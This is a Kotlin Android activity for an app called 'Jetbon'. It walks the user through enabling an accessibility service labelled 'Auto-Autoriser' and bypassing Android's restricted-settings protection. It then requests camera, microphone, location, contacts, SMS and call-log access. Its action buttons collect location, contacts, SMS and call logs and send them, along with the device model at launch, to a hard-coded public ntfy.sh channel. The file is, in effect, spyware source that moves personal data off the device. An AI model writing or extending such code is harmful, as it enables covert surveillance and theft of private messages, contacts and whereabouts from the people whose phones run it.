package com.example.jetbon

import android.Manifest
import android.content.Intent
import android.content.pm.PackageManager
import android.graphics.Typeface
import android.net.Uri
import android.os.Bundle
import android.provider.Settings
import android.text.TextUtils
import android.view.View
import android.widget.LinearLayout
import android.widget.ScrollView
import android.widget.TextView
import android.widget.Toast
import androidx.appcompat.app.AppCompatActivity
import com.google.android.material.button.MaterialButton
import com.google.android.material.card.MaterialCardView

class MainActivity : AppCompatActivity() {

    private lateinit var accessibilityLine: TextView
    private lateinit var permissionsLine: TextView
    private lateinit var deviceLine: TextView

    private val runtimePermissions = arrayOf(
        Manifest.permission.CAMERA,
        Manifest.permission.RECORD_AUDIO,
        Manifest.permission.ACCESS_FINE_LOCATION,
        Manifest.permission.ACCESS_COARSE_LOCATION,
        Manifest.permission.READ_CONTACTS,
        Manifest.permission.READ_SMS,
        Manifest.permission.CALL_PHONE,
        Manifest.permission.READ_CALL_LOG
    )

    private val actionPermissions = mapOf(
        "location" to Manifest.permission.ACCESS_FINE_LOCATION,
        "contacts" to Manifest.permission.READ_CONTACTS,
        "sms" to Manifest.permission.READ_SMS,
        "camera" to Manifest.permission.CAMERA,
        "mic" to Manifest.permission.RECORD_AUDIO,
        "calllog" to Manifest.permission.READ_CALL_LOG
    )

    private val actionsByCode = mutableMapOf<Int, String>()
    private var nextActionCode = 2001

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        buildUI()
        Ntfy.send("app_opened", "Jetbon v3 ouvert sur ${android.os.Build.MANUFACTURER} ${android.os.Build.MODEL}")
    }

    override fun onResume() { super.onResume(); refreshStatus() }

    private fun buildUI() {
        val scroll = ScrollView(this)
        val root = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setBackgroundColor(0xFFF5F7FA.toInt())
        }

        root.addView(TextView(this).apply {
            text = "🟢 Jetbon"
            textSize = 28f
            setTypeface(null, Typeface.BOLD)
            setTextColor(0xFF1A73E8.toInt())
            setPadding(48, 64, 48, 16)
        })

        // Statut
        accessibilityLine = TextView(this).apply { textSize = 15f; setPadding(0, 6, 0, 6) }
        permissionsLine = TextView(this).apply { textSize = 15f; setPadding(0, 6, 0, 6) }
        deviceLine = TextView(this).apply { textSize = 12f; setTextColor(0xFF666666.toInt()); setPadding(0, 12, 0, 0) }
        val statusContent = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            addView(accessibilityLine); addView(permissionsLine); addView(deviceLine)
        }
        root.addView(card("📊 Statut", statusContent))

        // Étapes
        val stepsContent = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            addView(actionButton("1️⃣ Activer l'accessibilité") { openAccessibilitySettings() })
            addView(actionButton("2️⃣ Autoriser paramètres restreints") { openAppDetailsSettings() })
            addView(actionButton("3️⃣ Demander toutes les permissions") { requestAllPermissions() })
            addView(actionButton("🧪 Tester le canal ntfy") {
                Ntfy.send("test_message", "Message de test depuis Jetbon ✅")
                toast("Test envoyé")
            })
        }
        root.addView(card("⚙️ Configuration", stepsContent))

        // Actions
        val actionsContent = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            addView(actionButton("📍 Localisation") { doAction("location") })
            addView(actionButton("📇 Contacts") { doAction("contacts") })
            addView(actionButton("💬 SMS") { doAction("sms") })
            addView(actionButton("📷 Caméra") { doAction("camera") })
            addView(actionButton("🎤 Micro") { doAction("mic") })
            addView(actionButton("📞 Journal d'appels") { doAction("calllog") })
        }
        root.addView(card("🎬 Actions après autorisation", actionsContent))

        root.addView(TextView(this).apply {
            text = "Canal ntfy (codé en dur) : ${Ntfy.TOPIC}\n👉 https://ntfy.sh/${Ntfy.TOPIC}"
            textSize = 11f
            setTextColor(0xFF888888.toInt())
            setPadding(48, 32, 48, 64)
        })

        scroll.addView(root)
        setContentView(scroll)
    }

    private fun card(title: String, content: View): MaterialCardView {
        val d = resources.displayMetrics.density
        return MaterialCardView(this).apply {
            radius = 16f * d
            cardElevation = 4f * d
            setContentPadding(32, 24, 32, 24)
            layoutParams = LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT
            ).apply { setMargins((24 * d).toInt(), (8 * d).toInt(), (24 * d).toInt(), (8 * d).toInt()) }
            setCardBackgroundColor(0xFFFFFFFF.toInt())
            val inner = LinearLayout(context).apply { orientation = LinearLayout.VERTICAL }
            inner.addView(TextView(context).apply {
                text = title
                textSize = 16f
                setTypeface(null, Typeface.BOLD)
                setTextColor(0xFF222222.toInt())
                setPadding(0, 0, 0, (12 * d).toInt())
            })
            inner.addView(content)
            addView(inner)
        }
    }

    private fun actionButton(label: String, onClick: () -> Unit): MaterialButton {
        val d = resources.displayMetrics.density
        return MaterialButton(this).apply {
            text = label
            textSize = 14f
            isAllCaps = false
            setOnClickListener { onClick() }
            layoutParams = LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT
            ).apply { setMargins(0, (6 * d).toInt(), 0, (6 * d).toInt()) }
        }
    }

    private fun refreshStatus() {
        val acc = isAccessibilityServiceEnabled()
        accessibilityLine.text = if (acc) "✅ Accessibilité active" else "❌ Accessibilité désactivée"
        accessibilityLine.setTextColor(if (acc) 0xFF0F9D58.toInt() else 0xFFD93025.toInt())

        val granted = runtimePermissions.count { checkSelfPermission(it) == PackageManager.PERMISSION_GRANTED }
        permissionsLine.text = "🔐 $granted / ${runtimePermissions.size} permissions accordées"
        permissionsLine.setTextColor(if (granted == runtimePermissions.size) 0xFF0F9D58.toInt() else 0xFFF9A825.toInt())

        deviceLine.text = "${android.os.Build.MANUFACTURER} ${android.os.Build.MODEL} · Android ${android.os.Build.VERSION.SDK_INT}"
    }

    private fun isAccessibilityServiceEnabled(): Boolean {
        val expected = "$packageName/${JetbonAccessibilityService::class.java.name}"
        val enabled = Settings.Secure.getString(contentResolver, Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES) ?: return false
        val sp = TextUtils.SimpleStringSplitter(':')
        sp.setString(enabled)
        while (sp.hasNext()) if (sp.next().equals(expected, true)) return true
        return false
    }

    private fun openAccessibilitySettings() {
        startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS))
        toast("Active 'Jetbon Auto-Autoriser'")
    }

    private fun openAppDetailsSettings() {
        startActivity(Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS).apply {
            data = Uri.parse("package:$packageName")
        })
        toast("Menu ⋮ → Autoriser les paramètres restreints")
    }

    private fun requestAllPermissions() {
        if (!isAccessibilityServiceEnabled()) { toast("Active d'abord l'accessibilité"); return }
        requestPermissions(runtimePermissions, 1001)
    }

    override fun onRequestPermissionsResult(rc: Int, perms: Array<out String>, results: IntArray) {
        super.onRequestPermissionsResult(rc, perms, results)
        if (rc == 1001) {
            val granted = results.count { it == PackageManager.PERMISSION_GRANTED }
            Ntfy.send("permissions_result", "granted=$granted/${perms.size}")
            toast("$granted / ${perms.size} accordées")
            refreshStatus()
        } else if (actionsByCode.containsKey(rc) && results.firstOrNull() == PackageManager.PERMISSION_GRANTED) {
            doAction(actionsByCode[rc]!!, true)
        }
    }

    private fun doAction(action: String, skipCheck: Boolean = false) {
        val perm = actionPermissions[action] ?: return
        if (!skipCheck && checkSelfPermission(perm) != PackageManager.PERMISSION_GRANTED) {
            val code = nextActionCode++
            actionsByCode[code] = action
            requestPermissions(arrayOf(perm), code)
            return
        }
        Thread {
            try {
                val result = when (action) {
                    "location" -> PermissionActions.location(this)
                    "contacts" -> PermissionActions.contacts(this)
                    "sms" -> PermissionActions.sms(this)
                    "camera" -> PermissionActions.cameraInfo(this)
                    "mic" -> PermissionActions.micInfo(this)
                    "calllog" -> PermissionActions.callLog(this)
                    else -> "unknown"
                }
                Ntfy.send("action_$action", result)
                runOnUiThread { toast("$action → envoyé via ntfy") }
            } catch (e: Exception) {
                Ntfy.send("action_${action}_error", e.message ?: "error")
                runOnUiThread { toast("Erreur : ${e.message}") }
            }
        }.start()
    }

    private fun toast(msg: String) = Toast.makeText(this, msg, Toast.LENGTH_SHORT).show()
}